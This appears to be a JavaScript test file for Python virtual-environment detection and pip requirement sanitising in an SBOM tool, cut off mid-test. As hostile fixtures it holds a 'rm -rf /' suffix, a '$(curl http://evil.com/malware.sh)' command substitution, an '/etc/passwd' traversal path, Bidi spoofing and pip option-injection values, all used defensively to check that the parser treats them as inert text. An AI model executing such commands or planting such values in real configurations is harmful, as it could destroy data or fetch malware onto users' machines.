import {
  existsSync,
  mkdirSync,
  mkdtempSync,
  readdirSync,
  readFileSync,
  realpathSync,
  rmSync,
  symlinkSync,
  writeFileSync,
} from "node:fs";
import { tmpdir } from "node:os";
import { basename, join, resolve, sep } from "node:path";
import process from "node:process";

import esmock from "esmock";
import { assert, describe, it } from "poku";
import sinon from "sinon";

import { getNoteGroups, getNotes } from "../core/notes.js";
import { resetRunState } from "../core/runState.js";
import {
  get_python_command_from_env,
  getPipFrozenTree,
  getPoetryInstallArgs,
  getPyModules,
  getVenvMetadata,
  hasPythonSources,
  isFirstPartyModule,
  isPoetry2Project,
  mapInstalledPyModules,
  pipRequirementForComponent,
  resolvePipArgPaths,
  secureModePipBuildReason,
} from "./pythonutils.js";

const baseTempDir = mkdtempSync(join(tmpdir(), "venv-poku-tests-"));
process.on("exit", () => {
  try {
    rmSync(baseTempDir, { recursive: true, force: true });
  } catch (_e) {
    // Ignore cleanup errors
  }
});

/**
 * Helper function to scaffold a mock environment
 */
const createMockEnv = (subDir, files = {}) => {
  const envPath = join(baseTempDir, subDir);
  mkdirSync(envPath, { recursive: true });
  for (const [filePath, content] of Object.entries(files)) {
    const fullPath = join(envPath, filePath);
    mkdirSync(dirname(fullPath), { recursive: true });
    writeFileSync(fullPath, content);
  }
  return envPath;
};

const dirname = (path) => {
  const parts = path.split(sep);
  parts.pop();
  return parts.join(sep);
};

describe("getVenvMetadata - Baseline & System Environments", () => {
  it("should return system type when no environment variables are provided", () => {
    const meta = getVenvMetadata({});
    assert.deepStrictEqual(meta.type, "system");
    assert.deepStrictEqual(meta.isActive, false);
    assert.deepStrictEqual(meta.path, null);
  });

  it("should return system type when missing VIRTUAL_ENV path doesn't exist", () => {
    const meta = getVenvMetadata({ VIRTUAL_ENV: "/non/existent/path/123" });
    assert.deepStrictEqual(meta.type, "unknown");
    assert.deepStrictEqual(meta.isActive, true);
    assert.deepStrictEqual(meta.path, "/non/existent/path/123");
  });
});

describe("getVenvMetadata - Standard & Modern Python Tools", () => {
  it("should detect a standard venv", () => {
    const venvPath = createMockEnv("standard_venv", {
      "pyvenv.cfg": "version_info = 3.10.4",
      "bin/python3": "",
      "Scripts/python.exe": "",
    });

    const meta = getVenvMetadata({ VIRTUAL_ENV: venvPath });
    assert.deepStrictEqual(meta.type, "venv");
    assert.deepStrictEqual(meta.pythonVersion, "3.10.4");
    assert.deepStrictEqual(meta.isActive, true);
    assert.ok(
      meta.pythonExecutable !== null,
      "Should resolve a python executable",
    );
  });

  it("should detect UV environments and extract versions", () => {
    const uvPath = createMockEnv("uv_env", {
      "pyvenv.cfg": "version_info = 3.12.1\nuv = 0.1.24\nhome = /usr/bin",
    });

    const meta = getVenvMetadata({ VIRTUAL_ENV: uvPath });
    assert.deepStrictEqual(meta.type, "uv");
    assert.deepStrictEqual(meta.pythonVersion, "3.12.1");
    assert.deepStrictEqual(meta.toolVersion, "0.1.24");
    assert.deepStrictEqual(meta.uv.version, "0.1.24");
  });

  it("should detect in-project Poetry environments", () => {
    const projectPath = createMockEnv("poetry_project", {
      ".venv/pyvenv.cfg": "version_info = 3.11.0",
      "poetry.lock": 'poetry-version = "1.5.0"\n',
    });

    const meta = getVenvMetadata({ VIRTUAL_ENV: join(projectPath, ".venv") });
    assert.deepStrictEqual(meta.type, "poetry");
    assert.deepStrictEqual(meta.toolVersion, "1.5.0");
    assert.deepStrictEqual(meta.poetry.projectRoot, projectPath);
  });

  it("should detect global cache Pipenv environments", () => {
    const globalCachePath = createMockEnv(
      `cache${sep}.virtualenvs${sep}myproject-xYz123`,
      {
        "pyvenv.cfg": "version_info = 3.9.0",
      },
    );

    const meta = getVenvMetadata({ VIRTUAL_ENV: globalCachePath });
    assert.deepStrictEqual(meta.type, "pipenv");
  });
});

describe("getVenvMetadata - Modern Build Tools (Rye, Hatch, PDM)", () => {
  it("should detect Rye environments via active flag", () => {
    const ryePath = createMockEnv("rye_env", {
      "pyvenv.cfg": "version_info = 3.10.0",
    });
    const meta = getVenvMetadata({ RYE_ACTIVE: "1", VIRTUAL_ENV: ryePath });
    assert.deepStrictEqual(meta.type, "rye");
  });

  it("should detect PDM environments via lock file", () => {
    const pdmPath = createMockEnv("pdm_project", {
      ".venv/pyvenv.cfg": "version_info = 3.11.2",
      "pdm.lock": "",
    });
    const meta = getVenvMetadata({ VIRTUAL_ENV: join(pdmPath, ".venv") });
    assert.deepStrictEqual(meta.type, "pdm");
  });

  it("should detect Hatch environments via path heuristics", () => {
    const hatchPath = createMockEnv(
      `my_app${sep}.hatch${sep}env${sep}default`,
      {
        "pyvenv.cfg": "version_info = 3.12.0",
      },
    );
    const meta = getVenvMetadata({ VIRTUAL_ENV: hatchPath });
    assert.deepStrictEqual(meta.type, "hatch");
  });
});

describe("getVenvMetadata - Conda, Miniconda, and Pixi", () => {
  it("should detect standard Conda environments and parse packages", () => {
    const condaPath = createMockEnv("conda_env", {
      "conda-meta/history": "==> 2023-01-01 <==\n# conda version: 23.7.2",
      "conda-meta/python-3.11.5.json": '{"version": "3.11.5", "build": "h123"}',
    });

    const meta = getVenvMetadata({ CONDA_PREFIX: condaPath });
    assert.deepStrictEqual(meta.type, "conda");
    assert.deepStrictEqual(meta.toolVersion, "23.7.2");
    assert.deepStrictEqual(meta.pythonVersion, "3.11.5");
  });

  it("should detect Miniconda if prefix contains mini", () => {
    const minicondaPath = createMockEnv("miniconda3", {
      "conda-meta/history": "",
    });

    const meta = getVenvMetadata({ CONDA_PREFIX: minicondaPath });
    assert.deepStrictEqual(meta.type, "miniconda");
  });

  it("should detect Pixi environments based on environment variables", () => {
    const pixiProjectPath = createMockEnv("pixi_proj", {
      ".pixi/envs/default/conda-meta/history": "",
    });

    const meta = getVenvMetadata({
      PIXI_PROJECT_ROOT: pixiProjectPath,
      PIXI_ENVIRONMENT_NAME: "default",
    });
    assert.deepStrictEqual(meta.type, "pixi");
    assert.deepStrictEqual(meta.isActive, true);
    assert.deepStrictEqual(meta.pixi.projectRoot, pixiProjectPath);
  });
});

describe("getVenvMetadata - Bazel & Pyenv Edge Cases", () => {
  it("should detect Bazel hermetic runfiles environments", () => {
    const bazelMeta = getVenvMetadata({}, "/app/bazel-out/k8-opt/bin/my_venv");
    assert.deepStrictEqual(bazelMeta.type, "bazel");
  });

  it("should detect Bazel via WORKSPACE variables", () => {
    const bazelMeta = getVenvMetadata(
      { BUILD_WORKSPACE_DIRECTORY: "/workspace" },
      "/workspace/internal_venv",
    );
    assert.deepStrictEqual(bazelMeta.type, "bazel");
  });

  it("should detect Pyenv roots and extract version", () => {
    const pyenvRoot = createMockEnv("pyenv_home", {});
    const pyenvEnv = join(pyenvRoot, "versions", "3.10.9");

    const meta = getVenvMetadata({
      PYENV_ROOT: pyenvRoot,
      VIRTUAL_ENV: pyenvEnv,
    });
    assert.deepStrictEqual(meta.type, "pyenv");
    assert.deepStrictEqual(meta.pythonVersion, "3.10.9");
  });
});

describe("get_python_command_from_env executable logic", () => {
  it("should fallback to PYTHON_CMD if no executable is found", () => {
    const cmd = get_python_command_from_env({});
    assert.ok(cmd === "python" || cmd === "python3" || typeof cmd === "string");
  });

  it("should return the exact resolved executable path when available", () => {
    const isWin = process.platform === "win32";
    const exePath = isWin ? "Scripts/python.exe" : "bin/python";
    const envPath = createMockEnv("resolved_exe_env", {
      "pyvenv.cfg": "version_info = 3.9.0",
      [exePath]: "",
    });

    const cmd = get_python_command_from_env({ VIRTUAL_ENV: envPath });
    if (isWin) {
      assert.deepStrictEqual(cmd, join(envPath, "Scripts", "python.exe"));
    } else {
      assert.deepStrictEqual(cmd, join(envPath, "bin", "python"));
    }
  });
});

describe("getVenvMetadata - Unicode and Bi-directional (Bidi) Paths", () => {
  it("should handle paths with emojis and complex Unicode", () => {
    const unicodePath = createMockEnv("项目_v1_📁_🐍", {
      "pyvenv.cfg": "version_info = 3.12.0",
      "bin/python3": "",
    });

    const meta = getVenvMetadata({ VIRTUAL_ENV: unicodePath });
    assert.deepStrictEqual(meta.type, "venv");
    assert.deepStrictEqual(meta.path, unicodePath);
    assert.deepStrictEqual(meta.pythonVersion, "3.12.0");
  });

  it("should handle Right-to-Left (RTL) Arabic/Hebrew and Bidi overrides in paths", () => {
    const bidiPath = createMockEnv("مجلد_פרויקט_\u202Eexe.elif\u202C", {
      "pyvenv.cfg": "version_info = 3.11.0",
    });

    const meta = getVenvMetadata({ VIRTUAL_ENV: bidiPath });
    assert.deepStrictEqual(meta.type, "venv");
    assert.deepStrictEqual(meta.path, bidiPath);
    assert.deepStrictEqual(meta.pythonVersion, "3.11.0");
  });
});

describe("getVenvMetadata - Malicious and Malformed Data Tolerances", () => {
  it("should safely parse malicious-looking injection strings in pyvenv.cfg", () => {
    const maliciousCfg = createMockEnv("malicious_cfg", {
      "pyvenv.cfg": `
        # Standard configs
        version_info = 3.10.4; rm -rf /
        
        # Fake UV injection
        uv = $(curl http://evil.com/malware.sh)
        
        # Bidi spoofing in keys
        \u202Eytiruces\u202C = true
        
        # Broken lines
        = empty key
        no value =
        many = equals = signs = here
      `,
    });

    const meta = getVenvMetadata({ VIRTUAL_ENV: maliciousCfg });
    assert.deepStrictEqual(meta.pythonVersion, "3.10.4; rm -rf /");
    assert.deepStrictEqual(meta.type, "uv");
    assert.deepStrictEqual(
      meta.toolVersion,
      "$(curl http://evil.com/malware.sh)",
    );
  });

  it("should survive gracefully when conda python JSON is corrupted/malformed", () => {
    const corruptCondaPath = createMockEnv("corrupt_conda", {
      "conda-meta/history": "# conda version: 24.1.0",
      "conda-meta/python-3.11.json": "{ version: '3.11.5', build: 'x', }",
    });

    const meta = getVenvMetadata({ CONDA_PREFIX: corruptCondaPath });
    assert.deepStrictEqual(meta.type, "conda");
    assert.deepStrictEqual(meta.toolVersion, "24.1.0");
    assert.deepStrictEqual(meta.pythonVersion, "unknown");
  });

  it("should handle regex bypass attempts in poetry.lock", () => {
    const trickyPoetryPath = createMockEnv("tricky_poetry", {
      ".venv/pyvenv.cfg": "version_info = 3.11.0",
      "poetry.lock": `
        [[package]]
        name = "poetry-version"
        version = "not-this-one"
        
        # poetry-version = "9.9.9"
        
        poetry-version   =   "1.5.0-rc.1+bidi\u202Espoof\u202C"
      `,
    });

    const meta = getVenvMetadata({
      VIRTUAL_ENV: join(trickyPoetryPath, ".venv"),
    });

    assert.deepStrictEqual(meta.type, "poetry");
    assert.deepStrictEqual(
      meta.toolVersion,
      "1.5.0-rc.1+bidi\u202Espoof\u202C",
    );
  });

  it("ignores a poetry.lock of long blank runs in linear time", () => {
    const blankPoetryPath = createMockEnv("blank_poetry", {
      ".venv/pyvenv.cfg": "version_info = 3.11.0",
      "poetry.lock": `${"\n".repeat(150000)}name = "demo"\n`,
    });
    const meta = getVenvMetadata({
      VIRTUAL_ENV: join(blankPoetryPath, ".venv"),
    });
    // Quadratic matching needs many seconds for this input.
    assert.deepStrictEqual(meta.type, "poetry");
  });

  it("should safely ignore huge binary/junk pyvenv.cfg files", () => {
    const buffer = Buffer.alloc(1024, 0); // 1KB of null bytes
    const junkCfgPath = createMockEnv("junk_cfg", {});
    writeFileSync(join(junkCfgPath, "pyvenv.cfg"), buffer);
    const meta = getVenvMetadata({ VIRTUAL_ENV: junkCfgPath });
    assert.deepStrictEqual(meta.type, "venv");
    assert.deepStrictEqual(meta.pythonVersion, "unknown");
  });
});

describe("getVenvMetadata - Directory Traversal and Suspicious Paths", () => {
  it("should handle directory traversal patterns in environment variables safely", () => {
    const traversalEnv = {
      VIRTUAL_ENV: "../../../../../etc/passwd",
      CONDA_PREFIX: "..\\..\\..\\Windows\\System32",
    };

    const meta = getVenvMetadata(traversalEnv);
    assert.deepStrictEqual(meta.type, "unknown");
    assert.deepStrictEqual(meta.path, "../../../../../etc/passwd");
  });

  const getWhitespaceTestPath = () => {
    if (process.platform === "win32") {
      return "my  weird   path\u00A0";
    }
    return "my\r\nweird\tpath";
  };

  it("should handle extreme whitespace characters in paths", () => {
    const whitespacePath = createMockEnv(getWhitespaceTestPath(), {
      "pyvenv.cfg": "version_info = 3.9",
    });
    const meta = getVenvMetadata({ VIRTUAL_ENV: whitespacePath });
    assert.deepStrictEqual(meta.type, "venv");
    assert.deepStrictEqual(meta.path, whitespacePath);
  });
});

describe("getVenvMetadata - Env Variable Precedence & Overrides", () => {
  it("should prioritize explicitPath over any environment variable", () => {
    const explicitDir = createMockEnv("explicit_override", {
      "pyvenv.cfg": "version_info = 3.9.0",
    });
    const envDir = createMockEnv("env_override", {
      "pyvenv.cfg": "version_info = 3.10.0",
    });

    const meta = getVenvMetadata({ VIRTUAL_ENV: envDir }, explicitDir);

    assert.deepStrictEqual(meta.path, explicitDir);
    assert.deepStrictEqual(meta.pythonVersion, "3.9.0");
    assert.deepStrictEqual(meta.isActive, false);
  });

  it("should prioritize VIRTUAL_ENV over CONDA_PREFIX if both exist", () => {
    const meta = getVenvMetadata({
      VIRTUAL_ENV: "/fake/venv/path",
      CONDA_PREFIX: "/fake/conda/path",
    });

    assert.deepStrictEqual(meta.path, "/fake/venv/path");
  });

  it("should fallback gracefully to CONDA_PYTHON_EXE if CONDA_PREFIX is missing", () => {
    const fakeExeDir = createMockEnv("fake_conda_exe", {
      python: "",
    });
    const exePath = join(fakeExeDir, "python");
    const meta = getVenvMetadata({ CONDA_PYTHON_EXE: exePath });
    assert.deepStrictEqual(meta.type, "conda");
    assert.deepStrictEqual(meta.pythonExecutable, exePath);
    assert.deepStrictEqual(meta.path, null);
    assert.deepStrictEqual(meta.isActive, false);
  });
});

describe("getVenvMetadata - File Read Errors and Malformed CFGs", () => {
  it("should parse pyvenv.cfg with bizarre spacing, missing spaces, and empty values", () => {
    const cfgPath = createMockEnv("weird_spacing", {
      "pyvenv.cfg": `
        # No spaces
        version_info=3.10.1
        # Huge gaps
        uv       =      0.1.2
        # Missing value
        empty_key = 
        # Missing key
        = orphan_value
      `,
    });

    const meta = getVenvMetadata({ VIRTUAL_ENV: cfgPath });

    assert.deepStrictEqual(meta.pythonVersion, "3.10.1");
    assert.deepStrictEqual(meta.type, "uv");
    assert.deepStrictEqual(meta.toolVersion, "0.1.2");
  });

  it("should not crash if pyvenv.cfg is actually a directory (EISDIR)", () => {
    const dirCfgPath = join(baseTempDir, "dir_cfg");
    mkdirSync(dirCfgPath, { recursive: true });
    mkdirSync(join(dirCfgPath, "pyvenv.cfg"));
    const meta = getVenvMetadata({ VIRTUAL_ENV: dirCfgPath });
    assert.deepStrictEqual(meta.type, "venv");
    assert.deepStrictEqual(meta.pythonVersion, "unknown");
  });

  it("should handle empty or unreadable conda-meta histories safely", () => {
    const emptyCondaPath = createMockEnv("empty_conda", {
      "conda-meta/history": "",
      "conda-meta/python-3.8.0.json": '{"version": "3.8.0"}',
    });

    const meta = getVenvMetadata({ CONDA_PREFIX: emptyCondaPath });

    assert.deepStrictEqual(meta.type, "conda");
    assert.deepStrictEqual(meta.toolVersion, null);
    assert.deepStrictEqual(meta.pythonVersion, "3.8.0");
  });
});

describe("getVenvMetadata - Modern Tool Local Environment (.venv) Markers", () => {
  it("should detect local Rye venv via project root markers", () => {
    const ryeProj = createMockEnv("rye_proj", {
      ".rye/config": "",
      "requirements.lock": "",
      ".venv/pyvenv.cfg": "version_info = 3.11.0",
    });
    const meta = getVenvMetadata({ VIRTUAL_ENV: join(ryeProj, ".venv") });
    assert.deepStrictEqual(meta.type, "rye");
  });

  it("should detect local PDM venv via project root pdm.lock", () => {
    const pdmProj = createMockEnv("pdm_proj", {
      "pdm.lock": "",
      ".venv/pyvenv.cfg": "version_info = 3.12.2",
    });
    const meta = getVenvMetadata({ VIRTUAL_ENV: join(pdmProj, ".venv") });
    assert.deepStrictEqual(meta.type, "pdm");
  });

  it("should NOT flag poetry/rye/pdm if the folder is NOT named '.venv'", () => {
    const customVenvProj = createMockEnv("custom_venv_proj", {
      "poetry.lock": "",
      "my-custom-env/pyvenv.cfg": "version_info = 3.9.0",
    });
    const meta = getVenvMetadata({
      VIRTUAL_ENV: join(customVenvProj, "my-custom-env"),
    });
    assert.deepStrictEqual(meta.type, "venv");
  });
});

describe("isFirstPartyModule()", () => {
  const proj = createMockEnv("first_party_proj", {
    "config.py": "",
    "app/__init__.py": "",
    "cli/__main__.py": "",
    "plugins/thing.py": "",
    "src/pkgname/__init__.py": "",
    "notes/README.md": "",
  });

  it("recognises a module file, a package, and a __main__-only package", () => {
    assert.deepStrictEqual(isFirstPartyModule(proj, "config"), true);
    assert.deepStrictEqual(isFirstPartyModule(proj, "app"), true);
    assert.deepStrictEqual(isFirstPartyModule(proj, "cli"), true);
  });

  it("recognises a PEP 420 namespace package with no __init__.py", () => {
    assert.deepStrictEqual(isFirstPartyModule(proj, "plugins"), true);
  });

  it("recognises a src/ layout package", () => {
    assert.deepStrictEqual(isFirstPartyModule(proj, "pkgname"), true);
  });

  it("does not claim a third-party distribution the project merely imports", () => {
    // The whole point: `flask` and `yaml` must still be attributed to pypi, or the
    // filter would delete real dependencies from the SBOM.
    for (const name of ["flask", "yaml", "requests", "pydantic"]) {
      assert.deepStrictEqual(isFirstPartyModule(proj, name), false, name);
    }
  });

  it("does not treat a directory without python sources as a module", () => {
    assert.deepStrictEqual(isFirstPartyModule(proj, "notes"), false);
  });

  it("recognises packages and modules kept deeper in a tool-heavy repository", () => {
    const tools = createMockEnv("first_party_tools", {
      "CMakeLists.txt": "",
      "dev_tools/pylibs/edgcmake/__init__.py": "",
      "dev_tools/pylibs/edgcmake/presets/__init__.py": "",
      "dev_tools/pylibs/edgsupport.py": "",
      "dev_tools/scripts/run_tests.py": "",
      ".venv/lib/python3.13/site-packages/requests/__init__.py": "",
      "vendor/site-packages/flask/__init__.py": "",
    });
    assert.deepStrictEqual(isFirstPartyModule(tools, "edgcmake"), true);
    // a module beside the packages of a source root
    assert.deepStrictEqual(isFirstPartyModule(tools, "edgsupport"), true);
    // a sub-package is reached through its top-level package, not by name
    assert.deepStrictEqual(isFirstPartyModule(tools, "presets"), false);
    // a script directory holding no package is not a source root
    assert.deepStrictEqual(isFirstPartyModule(tools, "run_tests"), false);
    // installed packages are not the project's
    assert.deepStrictEqual(isFirstPartyModule(tools, "requests"), false);
    assert.deepStrictEqual(isFirstPartyModule(tools, "flask"), false);
  });

  it("resolves packages that share ancestors to the same outermost package", () => {
    const nested = createMockEnv("first_party_nested", {
      "lib/top/__init__.py": "",
      "lib/top/mid/__init__.py": "",
      "lib/top/mid/one/__init__.py": "",
      "lib/top/mid/two/__init__.py": "",
      "lib/top/mid/two/deep/__init__.py": "",
      "other/gap/inner/__init__.py": "",
      "other/gap/inner/leaf/__init__.py": "",
    });
    assert.deepStrictEqual(isFirstPartyModule(nested, "top"), true);
    // "gap" holds no __init__.py, so the climb stops below it
    assert.deepStrictEqual(isFirstPartyModule(nested, "inner"), true);
    for (const name of ["mid", "one", "two", "deep", "leaf", "gap"]) {
      assert.deepStrictEqual(isFirstPartyModule(nested, name), false, name);
    }
  });

  it("probes each directory of a nested package chain once", async () => {
    const depth = 20;
    const leaves = 20;
    const chain = Array.from({ length: depth }, () => "p");
    const files = {};
    for (let i = 1; i <= depth; i++) {
      files[join(...chain.slice(0, i), "__init__.py")] = "";
    }
    for (let i = 0; i < leaves; i++) {
      files[join(...chain, `leaf${i}`, "__init__.py")] = "";
    }
    const nested = createMockEnv("first_party_chain", files);
    let probes = 0;
    const { projectModuleNames } = await esmock("./pythonutils.js", {
      "../core/fs.js": {
        safeExistsSync: (filePath) => {
          if (basename(filePath) === "__init__.py") {
            probes++;
          }
          return existsSync(filePath);
        },
      },
    });
    assert.deepStrictEqual([...projectModuleNames(nested)], ["p"]);
    // One probe per directory: every leaf climbing the whole chain would
    // take leaves x depth probes.
    assert.ok(probes <= depth + leaves, `${probes} probes`);
  });

  it("does not ask about paths outside the project through its symlinks", () => {
    // Creating a symlink needs a privilege on Windows.
    if (process.platform === "win32") {
      return;
    }
    // A link in the scanned tree is written by the project's author. Whether
    // the host has the path it names must not show in the answer, so the same
    // trees are built beside a host directory that has the targets and beside
    // one that lacks them.
    const answers = [true, false].map((present) => {
      const dir = createMockEnv(`first_party_links_${present}`, {
        "host/.keep": "",
        "proj/setup.py": "",
        "proj/real.txt": "",
        "nested/outer/inner/__init__.py": "",
      });
      const host = join(dir, "host");
      const linked = join(dir, "proj");
      if (present) {
        mkdirSync(join(host, "pkg"));
        writeFileSync(join(host, "pkg", "__init__.py"), "");
        writeFileSync(join(host, "insrc.py"), "");
      }
      // a module file, a package directory and a src/ layout that lead out of
      // the project
      symlinkSync(join(host, "pkg", "__init__.py"), join(linked, "leaf.py"));
      symlinkSync(join(host, "pkg"), join(linked, "linkedpkg"));
      symlinkSync(host, join(linked, "src"));
      // out through a host directory and back into the project
      symlinkSync(`${host}/pkg/../../proj/real.txt`, join(linked, "back.py"));
      // an enclosing package whose __init__.py leads out of the project
      const nested = join(dir, "nested");
      symlinkSync(
        join(host, "pkg", "__init__.py"),
        join(nested, "outer", "__init__.py"),
      );
      return [
        ...["leaf", "linkedpkg", "insrc", "back"].map((name) =>
          isFirstPartyModule(linked, name),
        ),
        isFirstPartyModule(nested, "inner"),
      ];
    });
    assert.deepStrictEqual(answers[0], answers[1]);
    assert.deepStrictEqual(answers[1], [false, false, false, false, true]);
  });

  it("follows symlinks that stay in the project", () => {
    if (process.platform === "win32") {
      return;
    }
    const linked = createMockEnv("first_party_inner_links", {
      "lib/real.py": "",
      "vendor/pk/mod.py": "",
      "python/insrc.py": "",
    });
    symlinkSync(join("lib", "real.py"), join(linked, "alias.py"));
    symlinkSync("alias.py", join(linked, "chained.py"));
    symlinkSync(join(linked, "lib", "real.py"), join(linked, "absolute.py"));
    symlinkSync(join("vendor", "pk"), join(linked, "pk"));
    symlinkSync("python", join(linked, "src"));
    symlinkSync("nothing-here", join(linked, "dangling.py"));
    symlinkSync("loop.py", join(linked, "loop.py"));
    for (const name of ["alias", "chained", "absolute", "pk", "insrc"]) {
      assert.deepStrictEqual(isFirstPartyModule(linked, name), true, name);
    }
    for (const name of ["dangling", "loop"]) {
      assert.deepStrictEqual(isFirstPartyModule(linked, name), false, name);
    }
  });

  it("returns false for unusable input and refuses path-shaped names", () => {
    assert.deepStrictEqual(isFirstPartyModule(proj, ""), false);
    assert.deepStrictEqual(isFirstPartyModule("", "app"), false);
    assert.deepStrictEqual(isFirstPartyModule(proj, undefined), false);
    assert.deepStrictEqual(isFirstPartyModule(proj, "../app"), false);
    assert.deepStrictEqual(isFirstPartyModule(proj, "a/b"), false);
  });
});

describe("isPoetry2Project()", () => {
  const pyprojectWithRequires = (subDir, requires) => {
    const dir = createMockEnv(subDir, {
      "pyproject.toml": requires
        ? `[build-system]\nrequires = [${requires.map((r) => JSON.stringify(r)).join(", ")}]\n`
        : "[project]\nname = 'demo'\n",
    });
    return join(dir, "pyproject.toml");
  };

  it("is true for poetry-core 2 and newer lower bounds", () => {
    assert.deepStrictEqual(
      isPoetry2Project(
        pyprojectWithRequires("poetry2_ge", ["poetry-core>=2.0.0"]),
      ),
      true,
    );
    assert.deepStrictEqual(
      isPoetry2Project(
        pyprojectWithRequires("poetry2_ge_lt", ["poetry-core>=2.0.0,<3.0.0"]),
      ),
      true,
    );
    assert.deepStrictEqual(
      isPoetry2Project(
        pyprojectWithRequires("poetry2_tilde", ["poetry-core ~=2.1"]),
      ),
      true,
    );
    assert.deepStrictEqual(
      isPoetry2Project(
        pyprojectWithRequires("poetry2_eq", ["poetry-core==2.1.3"]),
      ),
      true,
    );
    assert.deepStrictEqual(
      isPoetry2Project(
        pyprojectWithRequires("poetry2_caret", ["poetry-core^2.0"]),
      ),
      true,
    );
  });

  it("is false for poetry-core 1, other tools, and missing build-system", () => {
    assert.deepStrictEqual(
      isPoetry2Project(
        pyprojectWithRequires("poetry1_backend", ["poetry-core>=1.0.0"]),
      ),
      false,
    );
    assert.deepStrictEqual(
      isPoetry2Project(
        pyprojectWithRequires("setuptools_backend", [
          "setuptools>=61",
          "wheel",
        ]),
      ),
      false,
    );
    assert.deepStrictEqual(
      isPoetry2Project(pyprojectWithRequires("no_build_system", null)),
      false,
    );
  });

  it("is false for unreadable or missing pyproject.toml paths", () => {
    const dirEnv = createMockEnv("pyproject_is_dir", {});
    mkdirSync(join(dirEnv, "pyproject.toml"));
    assert.deepStrictEqual(
      isPoetry2Project(join(dirEnv, "pyproject.toml")),
      false,
    );
    assert.deepStrictEqual(
      isPoetry2Project(join(baseTempDir, "does-not-exist", "pyproject.toml")),
      false,
    );
  });
});

describe("getPoetryInstallArgs()", () => {
  it("adds --all-groups and --all-extras only for Poetry 2 projects", () => {
    const poetry2Dir = createMockEnv("install_args_poetry2", {
      "pyproject.toml": '[build-system]\nrequires = ["poetry-core>=2.0.0"]\n',
    });
    assert.deepStrictEqual(
      getPoetryInstallArgs(join(poetry2Dir, "pyproject.toml")),
      ["install", "-n", "--no-root", "--all-groups", "--all-extras"],
    );
    const poetry1Dir = createMockEnv("install_args_poetry1", {
      "pyproject.toml": '[build-system]\nrequires = ["poetry-core>=1.0.0"]\n',
    });
    assert.deepStrictEqual(
      getPoetryInstallArgs(join(poetry1Dir, "pyproject.toml")),
      ["install", "-n", "--no-root"],
    );
  });

  it("resolves the sibling pyproject.toml from a poetry.lock path", () => {
    const lockDir = createMockEnv("install_args_lock", {
      "poetry.lock": "",
      "pyproject.toml": '[build-system]\nrequires = ["poetry-core ~=2.1"]\n',
    });
    assert.deepStrictEqual(getPoetryInstallArgs(join(lockDir, "poetry.lock")), [
      "install",
      "-n",
      "--no-root",
      "--all-groups",
      "--all-extras",
    ]);
    const noPyprojectDir = createMockEnv("install_args_lock_no_pyproject", {
      "poetry.lock": "",
    });
    assert.deepStrictEqual(
      getPoetryInstallArgs(join(noPyprojectDir, "poetry.lock")),
      ["install", "-n", "--no-root"],
    );
  });
});

describe("pipRequirementForComponent()", () => {
  it("builds a named requirement from a name and a version or specifiers", () => {
    const projectDir = createMockEnv("pip_requirement_plain");
    assert.strictEqual(
      pipRequirementForComponent(
        { name: "requests", version: "2.32.0" },
        projectDir,
      ),
      "requests==2.32.0",
    );
    assert.strictEqual(
      pipRequirementForComponent(
        { name: "torch", version: "2.1.0+cpu" },
        projectDir,
      ),
      "torch==2.1.0+cpu",
    );
    assert.strictEqual(
      pipRequirementForComponent(
        {
          name: "Django",
          version: "latest",
          properties: [
            { name: "cdx:pypi:versionSpecifiers", value: ">=4.2,<5" },
          ],
        },
        projectDir,
      ),
      "Django>=4.2,<5",
    );
    assert.strictEqual(
      pipRequirementForComponent(
        {
          name: "six",
          properties: [
            { name: "cdx:pypi:versionSpecifiers", value: "(~=1.16)" },
          ],
        },
        projectDir,
      ),
      "six(~=1.16)",
    );
    assert.strictEqual(
      pipRequirementForComponent({ name: "six" }, projectDir),
      undefined,
    );
  });

  it("skips names, versions and specifiers pip would not read as a requirement", () => {
    const projectDir = createMockEnv("pip_requirement_skip", {
      "payload==1.0+x.tar.gz": "",
      "==1.0": "./payload\n",
    });
    for (const apkg of [
      // an option: pip install -r==1.0
      { name: "-r", version: "1.0" },
      { name: "--index-url", version: "1.0" },
      // a local project or an absolute path
      { name: "./payload", version: "1.0" },
      { name: "/tmp/payload", version: "1.0" },
      // a direct reference or a url
      { name: "payload @ https://example.com/payload.zip", version: "1.0" },
      { name: "https://example.com/payload.zip", version: "1.0" },
      { name: "payload", version: "1.0 @ https://example.com/payload.zip" },
      { name: "payload", version: "1.0; python_version>'3'" },
      { name: "payload-", version: "1.0" },
      { name: "", version: "1.0" },
      { name: undefined, version: "1.0" },
      // an archive shipped in the scanned directory
      { name: "payload", version: "1.0+x.tar.gz" },
      {
        name: "payload",
        properties: [
          { name: "cdx:pypi:versionSpecifiers", value: " @ ./payload" },
        ],
      },
      {
        name: "payload",
        properties: [
          { name: "cdx:pypi:versionSpecifiers", value: ">=1.0 -r==1.0" },
        ],
      },
      {
        name: "payload",
        properties: [{ name: "cdx:pypi:versionSpecifiers", value: "-1.0" }],
      },
    ]) {
      assert.strictEqual(
        pipRequirementForComponent(apkg, projectDir),
        undefined,
        JSON.stringify(apkg),
      );
    }
  });
});

describe("secureModePipBuildReason()", () => {
  it("refuses a project directory, an editable install and local or source targets", () => {
    const projectDir = createMockEnv("secure_pip_reasons", {
      "local-dir/setup.py": "",
      "payload.tar.gz": "",
    });
    const reasonFor = (content) => {
      const file = join(projectDir, "requirements.txt");
      writeFileSync(file, content);
      return secureModePipBuildReason(file, projectDir);
    };
    assert.ok(
      secureModePipBuildReason(join(projectDir, "setup.py"), projectDir),
    );
    assert.ok(
      secureModePipBuildReason(join(projectDir, "pyproject.toml"), projectDir),
    );
    for (const line of [
      "-e .",
      "--editable ./pkg",
      ".",
      "./local-dir",
      "../sibling",
      "/abs/dir",
      "local-dir/",
      "payload.tar.gz",
      "pkg @ file:///tmp/pkg",
      "pkg @ https://example.com/pkg-1.0.tar.gz",
      "git+https://example.com/org/pkg.git#egg=pkg",
      "--no-binary :all:",
      "--only-binary :none:",
    ]) {
      assert.ok(reasonFor(`requests==2.32.0\n${line}\n`), line);
    }
  });

  it("allows named requirements, wheels and options that keep --only-binary", () => {
    const projectDir = createMockEnv("secure_pip_allowed", {});
    const file = join(projectDir, "requirements.txt");
    writeFileSync(
      file,
      [
        "# comment",
        "requests==2.32.0 \\",
        "  --hash=sha256:abcd",
        "flask[async]>=3 ; python_version >= '3.9'",
        "pkg @ https://example.com/pkg-1.0-py3-none-any.whl",
        "--only-binary=:all:",
        "--index-url https://example.com/simple",
        "",
      ].join("\n"),
    );
    assert.strictEqual(secureModePipBuildReason(file, projectDir), undefined);
  });

  it("looks into included requirement files and survives an include loop", () => {
    const projectDir = createMockEnv("secure_pip_include", {
